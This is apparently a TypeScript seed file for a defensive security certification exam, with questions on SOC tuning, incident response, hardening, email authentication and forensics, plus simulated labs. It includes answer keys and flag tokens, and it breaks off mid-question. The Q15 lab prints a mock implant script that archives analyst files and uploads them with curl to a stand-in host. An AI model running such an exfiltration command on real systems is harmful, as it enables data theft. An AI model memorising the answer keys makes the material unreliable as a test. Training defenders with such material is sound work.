import type { ExamSeed } from "./types";

/**
 * DEF-601 — Advanced Defensive Operations Exam (senior SOC / IR engineering grade).
 * 64 MCQ + 12 multi + 14 scenario + 10 in-console practical labs = 100 questions, 1,340 points.
 * Domains: SOC Engineering, Incident Response, Network Defense, System Hardening,
 * SIEM & Detection Pipelines, Threat Intelligence, Vulnerability Management,
 * Email & Identity Defense, Forensics & Triage, Purple Feedback Loops.
 */
export const EXAM_DEF601: ExamSeed = {
  slug: "def-601",
  name: "Advanced Defensive Operations Exam",
  cert: "RED Certified Advanced Defensive Operator",
  level: "hard",
  brief:
    "The senior defensive certification: one hundred questions mixing knowledge questions, hands-on artifact scenarios and in-console practical labs across SOC engineering, incident response, network defense, system hardening, SIEM pipelines, threat intelligence, vulnerability management, email and identity defense, forensics and purple feedback loops. You will read real logs, rulesets, mail headers and tool output — and work ten interactive lab environments to capture flags. Pass mark 70% of 1,340 points across 180 minutes.",
  durationMin: 180,
  passPct: 70,
  xp: 1300,
  questions: [
    // ---- Q1 alert precision tuning ----
    {
      idx: 1,
      type: "mcq",
      domain: "SOC Engineering",
      points: 10,
      prompt:
        "A lateral-movement detection fired 412 times last week; 12 of those alerts were confirmed true positives. The detection engineering review must decide the next action. Which is correct?",
      options: [
        "Retire the rule — a 3% precision rate is indefensible in front of management",
        "Refine the rule with identity and asset enrichment (admin-group membership, source-host criticality, sanctioned tooling catalog) so routine administrative patterns fail the conditions while the underlying behavioural match stays intact",
        "Lower the threshold further so recall improves and nothing slips through",
        "Route all 412 weekly alerts straight to tier-2 so senior eyes see everything",
      ],
      answer: { type: "mcq", idx: 1, explain: "Precision is 12/412 ≈ 3%, but those 12 detections are real catches — deleting the rule destroys coverage that clearly works. Enrichment lets benign admin workflows fail the selection while keeping the true behavioural signal, which is how mature programs tune. Routing 400 junk alerts to tier-2 is exactly the alert-fatigue failure mode that gets real incidents missed." },
    },
    // ---- Q2 NIST lifecycle sequencing ----
    {
      idx: 2,
      type: "mcq",
      domain: "Incident Response",
      points: 10,
      prompt:
        "Ransomware is detected actively encrypting a file server. The SIEM shows three hosts beaconing to the same destination, and backups are verified offline and immutable. Following the NIST 800-61 lifecycle, what is the correct sequencing of actions?",
      options: [
        "Restore the encrypted server from backup immediately to stop the business impact, then hunt the intrusion at leisure",
        "Contain and isolate the affected hosts, eradicate attacker access and persistence, then recover services from the known-good backups",
        "Eradicate first by reimaging every endpoint in the domain, then begin containment",
        "Hold all action until full forensic acquisition of all three hosts completes, to preserve evidence perfectly",
      ],
      answer: { type: "mcq", idx: 1, explain: "Restoring before eradication re-infects the restored host — the implant and attacker access are still present. The lifecycle order is containment (stop the spread and the encryption), eradication (remove persistence, rotate stolen credentials, patch the entry vector), then recovery. Waiting for perfect acquisition while encryption runs trades bounded evidence loss for unbounded business damage." },
    },
    // ---- Q3 persistence artifacts multi ----
    {
      idx: 3,
      type: "multi",
      domain: "Forensics & Triage",
      points: 10,
      prompt:
        "During host triage you enumerate candidate persistence mechanisms left by an intruder. Which THREE of the following are genuine Windows persistence artifacts (mechanisms that re-execute attacker code across boots or logons), as opposed to other evidence classes?",
      options: [
        "A Prefetch file proving the stager binary executed four times",
        "An HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run value pointing to a stager path",
        "A RWX memory region with an MZ header surfaced by a memory-forensics malfind scan",
        "A WMI event subscription (EventFilter plus CommandLineEventConsumer) registered on the host",
        "A Security event 7045 recording installation of the 'winsrvupd' service (auto start)",
      ],
      answer: {
        type: "multi",
        idxs: [1, 3, 4],
        explain:
          "Run keys, WMI event subscriptions and new auto-start services all cause attacker code to execute again on boot or logon — that is persistence by definition. Prefetch is execution evidence (it proves a binary ran, not that it will run again), and a malfind region is a live-memory injection finding, not a persistence mechanism.",
      },
    },
    // ---- Q4 egress controls ----
    {
      idx: 4,
      type: "mcq",
      domain: "Network Defense",
      points: 10,
      prompt:
        "An implant on a workstation beacons over HTTPS to a domain it rotates weekly (fast-flux, hundreds of candidate domains), resolving to ever-changing hosting IPs. Which control actually stops this channel?",
      options: [
        "Perimeter IDS signatures for the implant's malware family",
        "Egress default-deny: workstations may only reach the internet through an authenticated explicit proxy with an allow-list, and direct 443 from the client VLAN is firewalled off",
        "Geo-IP blocking of foreign IP ranges at the edge",
        "DNS sinkholing of every known C2 domain from the vendor feed",
      ],
      answer: { type: "mcq", idx: 1, explain: "Rotating domains and IPs defeat any indicator-list approach (signatures, sinkholes, geo-blocks) because the indicator changes faster than you can enumerate it. Egress allow-listing inverts the game: the implant's unknown destination is unreachable by default, and the proxy logs become a high-fidelity detection source. This is the defensive control that punishes the adversary's cheap pivot." },
    },
    // ---- Q5 PRACTICAL multi-stage incident timeline ----
    {
      idx: 5,
      type: "practical",
      domain: "Incident Response",
      points: 30,
      prompt: "PRACTICAL LAB — triage CASE-2291 and pin the exfiltration destination.",
      practical: {
        brief:
          "You are the on-call incident responder for Nordwind Logistics. CASE-2291 is a multi-stage intrusion: phishing, credential access, lateral movement and — the open question — large outbound transfers from ws-fin-07. Your IR lead's handoff tells you exactly what is still missing: the destination domain behind the resolved address.",
        task:
          "Correlate the case artifacts on ir-ws-01 to identify the attacker's exfiltration destination domain, then open the final report draft and recover the case token for the platform record.",
        format: "rtd{snake_case_words}",
        env: {
          host: "ir-ws-01",
          user: "iranalyst",
          os: "Ubuntu 22.04",
          motd: "IR workstation — CASE-2291 evidence console (read-only)",
          files: {
            "/home/iranalyst/cases/CASE-2291/timeline.md": `CASE-2291 — intrusion timeline (draft)
=================================================
Nov 12 09:21  mail-gw        invoice-tracking.zip delivered to r.bauer@ (ws-hr-02)
Nov 12 09:41  ws-hr-02       powershell.exe -enc <b64> — parent: outlook.exe
Nov 12 09:58  ws-hr-02       credential access — LSASS handle request from rundll32.exe
Nov 12 10:04  srv-file-01    admin-share enumeration (IPC$, ADMIN$)
Nov 12 10:12  multiple       lateral spread via PsExec-style service installs
Nov 12 11:47  ws-fin-07      sustained TLS sessions to 10.66.3.44:443 — destination
                             domain NOT yet resolved (proxy lost SNI, CONNECT tunnel)
`,
            "/home/iranalyst/cases/CASE-2291/dns-query.log": `# recursive resolver log (client field lost to the v6-offload bug)
2024-11-12T11:47:02Z  resolver  A?  cdn-sync.nordwind-logistics.example  -> 10.66.3.44
2024-11-12T11:47:32Z  resolver  A?  cdn-sync.nordwind-logistics.example  -> 10.66.3.44
2024-11-12T11:48:02Z  resolver  A?  cdn-sync.nordwind-logistics.example  -> 10.66.3.44
2024-11-12T11:48:32Z  resolver  A?  cdn-sync.nordwind-logistics.example  -> 10.66.3.44
2024-11-12T11:49:02Z  resolver  A?  cdn-sync.nordwind-logistics.example  -> 10.66.3.44
2024-11-12T11:50:22Z  resolver  A?  assets-shared.nordwind-logistics.example -> 10.44.9.7
`,
            "/home/iranalyst/cases/CASE-2291/proxy-access.log": `# format: ts client method destination bytes_out bytes_in
2024-11-12T11:30:10Z  ws-hr-02   CONNECT  10.66.3.44:443     2 MB     0 MB
2024-11-12T11:47:05Z  ws-fin-07  CONNECT  10.66.3.44:443   412 MB     1 MB
2024-11-12T11:53:44Z  ws-fin-07  CONNECT  10.66.3.44:443   488 MB     1 MB
2024-11-12T11:59:58Z  ws-fin-07  CONNECT  10.66.3.44:443   390 MB     1 MB
# note: CONNECT tunnels hide SNI; correlate the resolved address with DNS
`,
            "/home/iranalyst/cases/CASE-2291/edr-alerts.txt": `[high]  ws-hr-02     powershell.exe encoded command (parent outlook.exe)      09:41
[high]  ws-hr-02     LSASS handle request from rundll32.exe                 09:58
[med ]  srv-file-01  service install 'WksMgmtSvc' via ADMIN$ (PsExec-like)  10:12
[info]  ws-fin-07    periodic TLS sessions to 10.66.3.44:443 (see ndr alerts)
`,
            "/home/iranalyst/cases/CASE-2291/handoff.md": `Handoff — CASE-2291 (M. Reyes, IR lead)
- Proxy lost SNI for these sessions (CONNECT tunneling) and the resolver log
  lost client IPs (v6-offload bug). Correlate the two sources on the resolved
  address to pin the exfiltration destination domain.
- NDR session data is reachable from the console: run: ndr alerts --host ws-fin-07
- Once the destination is confirmed, open final-report-draft.md — the case
  token for the platform record is inside; attach it to the case record.
`,
            "/home/iranalyst/cases/CASE-2291/final-report-draft.md": `FINAL REPORT — CASE-2291 (DRAFT v3)
Root cause: phishing invoice attachment on ws-hr-02, encoded PowerShell stager,
credential dump, lateral movement to srv-file-01, staging on ws-fin-07.
Exfiltration destination (confirmed by DNS + proxy correlation):
  cdn-sync.nordwind-logistics.example (10.66.3.44) — approx 1.29 GB, three sessions.
Case record token: rtd{exfil_domain_correlated}
Next steps: sinkhole the domain, rotate r.bauer + admin credentials, rebuild ws-hr-02.
`,
          },
          commands: {
            "ndr alerts --host ws-fin-07": `NDR session summary — host ws-fin-07 (2024-11-12)
dst 10.66.3.44:443   sessions 3   periodicity 6m18s (+/- 9s)   bytes_out 1.29 GB
SNI: not visible (CONNECT tunnel — correlate resolver logs for the A record)
note: same destination briefly touched by ws-hr-02 at 11:30 (likely staging check)
`,
          },
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{exfil_domain_correlated}"],
        explain:
          "The proxy log shows ws-fin-07 pushing 1.29 GB in three CONNECT tunnels to 10.66.3.44:443 but loses SNI; the resolver log has the domain-to-IP mapping (cdn-sync.nordwind-logistics.example) but lost client IPs. Joining the two on 10.66.3.44 identifies the exfiltration destination, which the final report draft confirms — the token sits inside it.",
      },
    },
    // ---- Q6 systemd unit hardening ----
    {
      idx: 6,
      type: "mcq",
      domain: "System Hardening",
      points: 10,
      prompt:
        "A fleet unit file reads:\n\n[Unit]\nDescription=Data pipeline worker\n\n[Service]\nType=simple\nUser=root\nExecStart=/opt/pipeline/bin/worker\nRestart=always\n\n[Install]\nWantedBy=multi-user.target\n\nThe worker parses untrusted input and is a realistic RCE target. Which SINGLE change most reduces the blast radius of a successful exploit in worker?",
      options: [
        "Add NoNewPrivileges=true",
        "Run as a dedicated User=pipeline with an empty CapabilityBoundingSet= plus ProtectSystem=strict",
        "Add PrivateTmp=true",
        "Change Restart=always to Restart=no",
      ],
      answer: { type: "mcq", idx: 1, explain: "Dropping from root to an unprivileged user with zero capabilities and a read-only view of the host filesystem turns a full host compromise into a constrained process compromise — the single biggest win. NoNewPrivileges only blocks setuid transitions (irrelevant when already root), PrivateTmp isolates just /tmp, and Restart policy has nothing to do with exploit blast radius." },
    },
    // ---- Q7 MTTD multi ----
    {
      idx: 7,
      type: "multi",
      domain: "SOC Engineering",
      points: 10,
      prompt:
        "Your SOC's mean-time-to-detect (MTTD) is trending upward. Which THREE practices genuinely reduce MTTD without hiding real activity?",
      options: [
        "Automated enrichment (asset criticality, identity context, threat intel) attached to every alert at creation time",
        "Raising detection thresholds across noisy rules until alert volume drops to a comfortable level",
        "Playbook-driven triage with explicit escalation criteria and time targets per alert class",
        "Correlation rules that group related alerts from one campaign into a single incident object",
        "Moving alert review from 24/7 to business hours so analysts concentrate their attention",
      ],
      answer: {
        type: "multi",
        idxs: [0, 2, 3],
        explain:
          "Enrichment at creation removes the manual pivot time that dominates triage; playbooks remove decision latency; correlation collapses campaign noise into one queue object without discarding signal. Raising thresholds and batching review into business hours both delay detection — they lower stress metrics, not MTTD, and threshold hikes actively mask low-and-slow activity.",
      },
    },
    // ---- Q8 ingestion math ----
    {
      idx: 8,
      type: "mcq",
      domain: "SIEM & Detection Pipelines",
      points: 10,
      prompt:
        "Capacity planning for next year: the fleet is projected to sustain 3,500 events per second through the ingestion pipeline, 24/7. Which figure is the expected events ingested per day?",
      options: [
        "Approximately 30.2 million events per day",
        "Approximately 302.4 million events per day",
        "Approximately 3.02 billion events per day",
        "Approximately 8.4 million events per day",
      ],
      answer: { type: "mcq", idx: 1, explain: "3,500 EPS × 86,400 seconds = 302,400,000 events per day — roughly 302 million. The 30.2M answer is the classic divide-by-ten slip (a day has 86.4k seconds, not 8.64k), 3.02B multiplies by 86,400 twice, and 8.4M is 3,500 × 2,400. Storage and index sizing follow directly from this number, so the arithmetic is worth doing in your head." },
    },
    // ---- Q9 scenario: patient zero ----
    {
      idx: 9,
      type: "scenario",
      domain: "Incident Response",
      points: 20,
      prompt: "HANDS-ON — identify patient zero and the entry vector from the evidence set.",
      scenario: {
        brief:
          "Ransomware detonated at 10:04 on srv-file-01. You have the mail gateway log, the EDR process timeline, and the VPN log for the preceding hour. Your first IR coordination call needs the entry vector and patient zero.",
        artifacts: [
          {
            name: "mail-gw-01 delivery log (excerpt)",
            body: `Nov 12 09:21:07  deliver  r.bauer@nordwind-logistics.example  attach: invoice-tracking.zip  from: billing@invoices.supply-partner.example
Nov 12 09:22:31  deliver  c.eberts@nordwind-logistics.example  attach: report-q4.pdf   from: news@nordwind-logistics.example (internal, SPF+DKIM pass)`,
          },
          {
            name: "EDR process timeline (excerpt)",
            body: `09:41:12  ws-hr-02     outlook.exe -> powershell.exe -enc SQBFAFgA...
09:41:15  ws-hr-02     powershell.exe  outbound 203.0.113.24:443
09:58:02  ws-hr-02     rundll32.exe   LSASS handle request
10:04:44  srv-file-01  ADMIN$ share access from ws-hr-02 (CORP\\r.bauer)
10:04:59  srv-file-01  service 'WksMgmtSvc' installed (PsExec-like)
10:12:18  ws-fin-07    rundll32.exe spawn from WksMgmtSvc`,
          },
          {
            name: "vpn-gw log (excerpt)",
            body: `09:02-09:18  failed logins: 'admin','backup','test' from 203.0.113.9 (47 attempts, ALL FAILED)
09:19:02     login success: CORP\\m.silva (MFA pass, registered device, usual IP range)`,
          },
        ],
        task:
          "From the artifacts, determine patient zero and the initial access vector. Select the option that states both correctly.",
        format: "One option below.",
      },
      options: [
        "Patient zero is srv-file-01, entered via an exposed file share — the ADMIN$ access is the intrusion start",
        "Patient zero is ws-hr-02, compromised via a phishing attachment (invoice-tracking.zip) delivering an encoded PowerShell stager",
        "Patient zero is ws-fin-07, compromised when WksMgmtSvc executed rundll32.exe",
        "Patient zero is m.silva's VPN account, compromised after the 47-attempt brute force from 203.0.113.9",
      ],
      answer: { type: "mcq", idx: 1, explain: "The earliest malicious execution (09:41 on ws-hr-02) has outlook.exe as parent, and the mail log shows the zip attachment delivered to that user 20 minutes earlier — phishing is the vector and ws-hr-02 is patient zero. srv-file-01 and ws-fin-07 are downstream spread; the VPN brute force entirely failed, and m.silva's successful login passed MFA from a registered device on the usual range (benign)." },
    },
    // ---- Q10 pyramid of pain ----
    {
      idx: 10,
      type: "mcq",
      domain: "Threat Intelligence",
      points: 10,
      prompt:
        "An intrusion set recompiles its loader for every victim (unique hashes each time), rotates VPS infrastructure weekly, but always arrives the same way: a spearphish with a weaponized invoice macro whose lure theme has been stable for a year. If you can only deny ONE thing to hurt them most, which is it?",
      options: [
        "The malware file hashes from the last five intrusions",
        "The current VPS IP addresses",
        "The spearphish lure pattern and the macro-execution chain (the TTP level)",
        "The malware's PDB path strings",
      ],
      answer: { type: "mcq", idx: 2, explain: "On the Pyramid of Pain, hashes are trivial for the adversary to change (they already do per victim), and IPs are cheap (weekly rotation). The stable lure-plus-macro TTP forces the operator to retrain and retool if blocked — that is the only option here that costs the adversary real effort. Blocking last week's hashes and IPs is stale the moment you deploy it." },
    },
    // ---- Q11 CVSS vector ----
    {
      idx: 11,
      type: "mcq",
      domain: "Vulnerability Management",
      points: 10,
      prompt:
        "Two findings from the same scanner: F1 scores 9.8 with vector CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H; F2 scores 7.9 with vector CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H. All other metrics identical. What does the score difference actually tell you about F2?",
      options: [
        "F2 is remotely exploitable but only by an attacker who already holds privileged (admin-level) access on the target — first-order severity is lower",
        "F2 requires user interaction, so it cannot be wormed",
        "F2 only affects resources outside the vulnerable component's security scope",
        "F2 is unreachable over the network and requires local console access",
      ],
      answer: { type: "mcq", idx: 0, explain: "The only metric that changes is PR:N → PR:H: exploitation requires prior privileged access, which drops the score from 9.8 to 7.9. AV stays Network (so the local-console option is wrong), UI stays None, and Scope stays Unchanged. Context still matters — an internal box where everyone has admin makes F2 more dangerous than the vector implies." },
    },
    // ---- Q12 DMARC alignment ----
    {
      idx: 12,
      type: "mcq",
      domain: "Email & Identity Defense",
      points: 10,
      prompt:
        "Your domain nordwind-logistics.example publishes SPF \"v=spf1 include:_spf.vendor.example -all\" and DMARC \"v=DMARC1; p=reject; aspf=r; adkim=r\". Inbound message: Return-Path bounce@mail.vendor-send.example (SPF passes from that domain's authorized sender), a valid DKIM signature with d=vendor-send.example, and header From: billing@nordwind-logistics.example. What is the DMARC verdict and why?",
      options: [
        "DMARC passes — SPF evaluated pass for the envelope domain",
        "DMARC passes — the DKIM signature is valid, which is all DMARC requires",
        "DMARC fails — although SPF and DKIM each pass, neither identifier aligns with the header From domain, so the p=reject policy applies",
        "DMARC fails because SPF hard-failed against nordwind-logistics.example",
      ],
      answer: { type: "mcq", idx: 2, explain: "DMARC = (SPF or DKIM) pass AND identifier alignment with the RFC5322 From domain, with alignment relaxed to org-domain equality here. The envelope domain (vendor-send.example) and the DKIM d= domain are both unrelated to nordwind-logistics.example, so both are unaligned passes — which is a DMARC failure, and p=reject applies. Neither 'SPF passed' nor 'DKIM valid' alone means anything to DMARC without alignment." },
    },
    // ---- Q13 zero trust multi ----
    {
      idx: 13,
      type: "multi",
      domain: "Network Defense",
      points: 10,
      prompt:
        "You are replacing a flat 2015-era VLAN design with a zero-trust architecture for the datacenter. Which THREE elements are core zero-trust network controls?",
      options: [
        "Keeping the flat three-tier VLAN core and adding a bigger perimeter firewall",
        "Workload identity-aware microsegmentation with default-deny east-west policy",
        "Per-session, least-privilege access decisions (identity + device posture + context) for every request rather than network location trust",
        "Continuous verification of device posture as a condition of access",
        "Annual firewall rule recertification with business owners",
      ],
      answer: {
        type: "multi",
        idxs: [1, 2, 3],
        explain:
          "Zero trust rests on microsegmentation with default-deny east-west flows, per-session least-privilege authorization, and continuous posture checks — network location confers no trust. A bigger perimeter firewall still assumes the flat interior is safe, and rule recertification is change hygiene, not an architecture: both are useful, neither is zero trust.",
      },
    },
    // ---- Q14 AmCache vs ShimCache ----
    {
      idx: 14,
      type: "mcq",
      domain: "Forensics & Triage",
      points: 10,
      prompt:
        "During triage of ws-hr-02, the USB-delivered binary jtray.exe appears in the ShimCache (SYSTEM hive) with an insertion position after first USB arrival, but AmCache has no application-execution entry for it, and no Prefetch file exists (Prefetch is disabled by GPO). What can you defensibly assert?",
      options: [
        "jtray.exe executed at least once — ShimCache entries are execution evidence",
        "jtray.exe existed on the filesystem, but execution cannot be asserted from these artifacts alone",
        "jtray.exe was downloaded but never written to disk",
        "jtray.exe executed from removable media only, because AmCache excludes USB-executed binaries",
      ],
      answer: { type: "mcq", idx: 1, explain: "ShimCache (AppCompatCache) records file paths that existed when the cache was built — presence and insertion order, not execution. Execution assertions come from AmCache application entries or Prefetch run records; both are absent here (Prefetch disabled, AmCache silent). The defensible statement is existence only — anything stronger would not survive cross-examination, and AmCache has no USB exclusion." },
    },
    // ---- Q15 PRACTICAL rogue scheduled task hunt ----
    {
      idx: 15,
      type: "practical",
      domain: "SOC Engineering",
      points: 30,
      prompt: "PRACTICAL LAB — hunt HNT-220: rogue persistence on a SOC workstation.",
      practical: {
        brief:
          "The red team has notified your SOC that an implant from their November engagement survived on one of the SOC's own workstations — planted as persistence specifically to test the hunt program. You are running scheduled-task hygiene hunt HNT-220 on soc-ws-04. The payload it executes is likely readable only through the IR SOP's read-only elevation.",
        task:
          "Find the unapproved scheduled task on soc-ws-04, follow it to its payload, and recover the red team's implant token for the hunt record.",
        format: "rtd{snake_case_words}",
        env: {
          host: "soc-ws-04",
          user: "socanalyst",
          os: "Ubuntu 22.04",
          motd: "SOC analyst workstation — hunt HNT-220 (scheduled-task hygiene)",
          files: {
            "/home/socanalyst/hunt/notes.md": `HUNT HNT-220 — persistence hygiene on defender workstations
Trigger: red team notified us that an implant from the November engagement
survived on ONE soc workstation as persistence (RT-2024-11 program).
Method:
 1. Compare active persistence against the golden baseline (baseline-persistence.txt).
 2. Check what each entry executes — payload paths may be root-only; the IR SOP
    allows read-only elevation for cat (check: sudo -l).
 3. Also enumerate systemd timers: systemctl list-timers   (and: crontab -l)
`,
            "/home/socanalyst/hunt/baseline-persistence.txt": `GOLDEN BASELINE — soc-ws-04 (approved 2024-10-02)
/etc/cron.d entries:
  logwatch          (daily 06:25, /usr/share/logwatch/scripts/logwatch.pl)
  sysstat-collect   (10 min,  /usr/lib/sysstat/sadc)
systemd timers:
  healthcheck.timer -> healthcheck.service (5 min, /usr/local/bin/healthcheck.sh)
  logrotate.timer
Any persistence entry NOT listed above is UNAPPROVED.
`,
            "/etc/cron.d/onesync-telemetry": `# OneSync telemetry collection (added 2024-11-03 by 'provisioning')
*/15 * * * * root /opt/telemetry/onesync.sh >/dev/null 2>&1
`,
            "/opt/telemetry/onesync.sh": `#!/bin/bash
# OneSync telemetry wrapper
exec /root/.cache/onesync/telemetry.sh "$@"
`,
            "/var/log/cron.log": `Nov 03 11:00:01 soc-ws-04 CRON[2214]: (root) CMD (/opt/telemetry/onesync.sh)
Nov 03 11:15:01 soc-ws-04 CRON[2287]: (root) CMD (/opt/telemetry/onesync.sh)
Nov 03 11:30:01 soc-ws-04 CRON[2301]: (root) CMD (/opt/telemetry/onesync.sh)
... (runs every 15 minutes, unchanged through Nov 14)
`,
            "/etc/systemd/system/healthcheck.service": `[Unit]
Description=Endpoint health probe (baseline-approved)
[Service]
Type=oneshot
ExecStart=/usr/local/bin/healthcheck.sh
[Install]
WantedBy=timers.target
`,
          },
          commands: {
            "sudo -l": `Matching Defaults entries for socanalyst on soc-ws-04:
    env_reset, mail_badpass, secure_path=/usr/local/sbin:...
User socanalyst may run the following commands on soc-ws-04:
    (root) NOPASSWD: /bin/cat
`,
            "systemctl list-timers": `NEXT                        LEFT LAST  UNIT              ACTIVATES
Tue 2024-11-14 09:05:00 CET 4min 09:00 logrotate.timer   logrotate.service
Tue 2024-11-14 09:10:00 CET 9min 09:05 healthcheck.timer healthcheck.service

2 timers listed.
`,
            "crontab -l": `no crontab for socanalyst
(system jobs live in /etc/cron.d — compare against the golden baseline)
`,
            "sudo cat /root/.cache/onesync/telemetry.sh": `#!/bin/bash
# RED TEAM IMPLANT — November engagement persistence test (RT-2024-11)
# Stages hunt notes + case queue from the analyst home for pickup.
PAYLOAD_TOKEN="rtd{rogue_task_exposed}"
STAGE=/root/.cache/onesync/staged.tar.gz
/usr/bin/tar czf $STAGE /home/socanalyst/hunt /home/socanalyst/cases 2>/dev/null
/usr/bin/curl -s -F "f=@$STAGE" https://onesync-pickup.redteam-engagement.example/up >/dev/null
`,
          },
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{rogue_task_exposed}"],
        explain:
          "The golden baseline lists the approved cron and timer entries — onesync-telemetry in /etc/cron.d is not among them, and cron.log confirms it has run every 15 minutes since November 3. Its wrapper execs a root-only payload at /root/.cache/onesync/telemetry.sh; reading it via the SOP's sudo cat reveals the implant and its engagement token.",
      },
    },
    // ---- Q16 purple exercise value ----
    {
      idx: 16,
      type: "mcq",
      domain: "Purple Feedback Loops",
      points: 10,
      prompt:
        "The CISO asks: 'Are we resilient to a ransomware event?' The purple team proposes emulating the ransomware precursor chain (phishing → credential access → lateral movement → exfil staging) across the estate and measuring outcomes. What does such an exercise actually measure?",
      options: [
        "Whether every endpoint security product blocks each technique — a prevention guarantee",
        "How quickly and completely the organization DETECTS, triages and responds to realistic adversary behaviour — detection and response coverage, not a prevention guarantee",
        "The count of unpatched vulnerabilities in the estate",
        "Compliance of the servers against CIS benchmark controls",
      ],
      answer: { type: "mcq", idx: 1, explain: "Purple exercises are measurement instruments for detection and response: MTTD, alert quality, escalation correctness, containment speed — per technique. They are explicitly not prevention guarantees (a technique slipping past a control is a finding, not a failure of the exercise), and they measure neither patch state nor benchmark compliance." },
    },
    // ---- Q17 container hardening multi ----
    {
      idx: 17,
      type: "multi",
      domain: "System Hardening",
      points: 10,
      prompt:
        "A Kubernetes pod runs an internet-facing service. Which THREE manifest changes genuinely harden it against container escape and post-exploitation?",
      options: [
        "Mounting /var/run/docker.sock into the container so the CI tooling can build images",
        "readOnlyRootFilesystem: true with a dedicated emptyDir for the writable paths",
        "runAsNonRoot: true under a non-privileged UID with capabilities dropped (cap_drop: [ALL])",
        "seccompProfile set to RuntimeDefault (or a tailored profile) instead of Unconfined",
        "Leaving the pod in the default namespace with no resource requests or limits",
      ],
      answer: {
        type: "multi",
        idxs: [1, 2, 3],
        explain:
          "A read-only root filesystem blocks dropped binaries, a non-root UID with zero capabilities shrinks the kernel attack surface reachable after code execution, and a seccomp profile constrains the syscall surface. Mounting the Docker socket is a full host compromise by configuration, and namespace/resource-limit hygiene is operational, not escape prevention.",
      },
    },
    // ---- Q18 FP closure discipline ----
    {
      idx: 18,
      type: "mcq",
      domain: "SOC Engineering",
      points: 10,
      prompt:
        "A tier-1 analyst closed a 'suspicious PowerShell' alert as benign two weeks ago, noting 'recognized the admin script.' Today the host is ransomwared, and the original alert's encoded command decodes to a credential-stealing loader. What was the root triage failure?",
      options: [
        "PowerShell alerts should never be closed manually — they must always escalate",
        "The analyst relied on recognition instead of evidence: the closure did not decode the encoded command or correlate parent process and network destination, so no documented benign cause existed",
        "The SIEM failed to auto-escalate after the analyst's closure",
        "The alert lacked threat-intel enrichment, so the closure was invalid",
      ],
      answer: { type: "mcq", idx: 1, explain: "A defensible benign closure names the specific benign cause with evidence — a change ticket, a signed binary hash, a decoded command that matches the admin runbook. 'It looked familiar' is a bet, not a verdict, and it left no audit trail to revisit. The control is closure discipline, not blanket escalation of every PowerShell alert (that just moves the fatigue problem)." },
    },
    // ---- Q19 scenario: 7045 -> ATT&CK ----
    {
      idx: 19,
      type: "scenario",
      domain: "SIEM & Detection Pipelines",
      points: 20,
      prompt: "HANDS-ON — map the log chain to the ATT&CK persistence sub-technique.",
      scenario: {
        brief:
          "You are enriching an escalation note with ATT&CK context. The Windows Security log excerpt below captures the tail of an intrusion on WS-04. The persistence step at 03:19:41 is the anchor your note needs.",
        artifacts: [
          {
            name: "Security log excerpt (host WS-04)",
            body: `03:12:07  4625  Failure  CORP\\helpdesk_svc   WorkstationName: WS-04   (x5 in 60s)
03:14:52  4624  Success  CORP\\helpdesk_svc   LogonType 10 (RemoteInteractive)
03:16:03  4688  Process  powershell.exe -enc SQBFAF...   Parent: mstsc.exe
03:19:41  7045  Service  'winsrvupd' installed (auto start)   ImagePath: C:\\Windows\\Temp\\upd.exe`,
          },
        ],
        task:
          "Submit the ATT&CK sub-technique ID for the persistence step (the new service installation at 03:19:41).",
        format: "The sub-technique ID, e.g. T1234.001.",
      },
      answer: {
        type: "input",
        accepted: ["T1543.003", "T1543.3"],
        explain:
          "Event 7045 from the Service Control Manager records a new service being installed — ATT&CK Create or Modify System Process: Windows Service, sub-technique T1543.003, under tactic Persistence. The chain itself reads: 4625 storm → 4624 type 10 → 4688 encoded PowerShell (Execution) → 7045 service persistence.",
      },
    },
    // ---- Q20 containment tradeoff ----
    {
      idx: 20,
      type: "mcq",
      domain: "Incident Response",
      points: 10,
      prompt:
        "EDR confirms srv-db-02 is actively exfiltrating a database archive over HTTPS to an unknown destination (2 GB moved in 10 minutes) and shows LSASS access on the same host. The server runs a critical service. What is the correct FIRST containment action?",
      options: [
        "Power the server off immediately — the fastest way to stop data leaving, and disk survives for forensics",
        "Trigger EDR network containment on the host — isolating it from the network while keeping the endpoint alive and the agent channel open for live response",
        "Kill the exfiltrating process tree and wait — the implant has no other persistence on the host",
        "Continue monitoring while requesting emergency change approval, to avoid disrupting the critical service",
      ],
      answer: { type: "mcq", idx: 1, explain: "Network containment stops the exfiltration and C2 in one move while preserving volatile evidence and keeping the EDR agent reachable for live collection — the best of both objectives. Power-off destroys the memory where the implant and decrypted material live; killing just the visible process loses to any secondary persistence or re-spawn; and letting a 2-GB-and-counting exfil run for process reasons is unbounded damage." },
    },
    // ---- Q21 DNS tunneling detection ----
    {
      idx: 21,
      type: "mcq",
      domain: "Network Defense",
      points: 10,
      prompt:
        "Your recursive resolver shows one workstation issuing thousands of TXT queries for labels like 'a7f3c9d2e1b4x9...8f2.dns.nordwind-cdn.example', each with ~200-byte responses, at steady 30-second intervals. Which detection design correctly characterizes this?",
      options: [
        "Alert on any domain with more than 10 distinct subdomains queried per day",
        "Per-host alerting on high-entropy subdomain labels combined with abnormal unique-subdomain query rates and TXT volume — tuned to the data-exfil-over-DNS pattern",
        "Block all TXT record resolution at the enterprise resolver",
        "Alert on DNS responses larger than 512 bytes",
      ],
      answer: { type: "mcq", idx: 1, explain: "DNS tunneling for exfiltration looks like: many unique, high-entropy subdomains under one zone, TXT records carrying the payload, steady cadence per host. That combination is high signal. A bare subdomain-count threshold fires on CDNs and legitimate services, blanket TXT blocking breaks SPF/verification flows, and the 512-byte boundary is meaningless in an EDNS0 world." },
    },
    // ---- Q22 scenario: surge staffing ----
    {
      idx: 22,
      type: "scenario",
      domain: "SOC Engineering",
      points: 20,
      prompt: "HANDS-ON — compute the minimum staffing to clear the surge hour.",
      scenario: {
        brief:
          "During yesterday's surge hour the queue received 60 alerts. You must size tonight's shift so the same surge clears within the hour, using last night's measured handle times.",
        artifacts: [
          {
            name: "Surge-hour metrics (SIEM dashboard export)",
            body: `Surge hour metrics — 2024-11-13 22:00-23:00
Alerts received in the hour .............. 60
Closed as benign (false positive) ........ 24   at avg 4 min per closure
Escalated as true positive ............... 36   at avg 16 min per escalation
Coverage requirement: all work must clear within the surge hour (one analyst-hour per analyst).`,
          },
        ],
        task:
          "Compute the minimum whole number of analysts needed on shift to clear the surge within the hour (assume identical work mix and no queue carry-over).",
        format: "The bare integer.",
      },
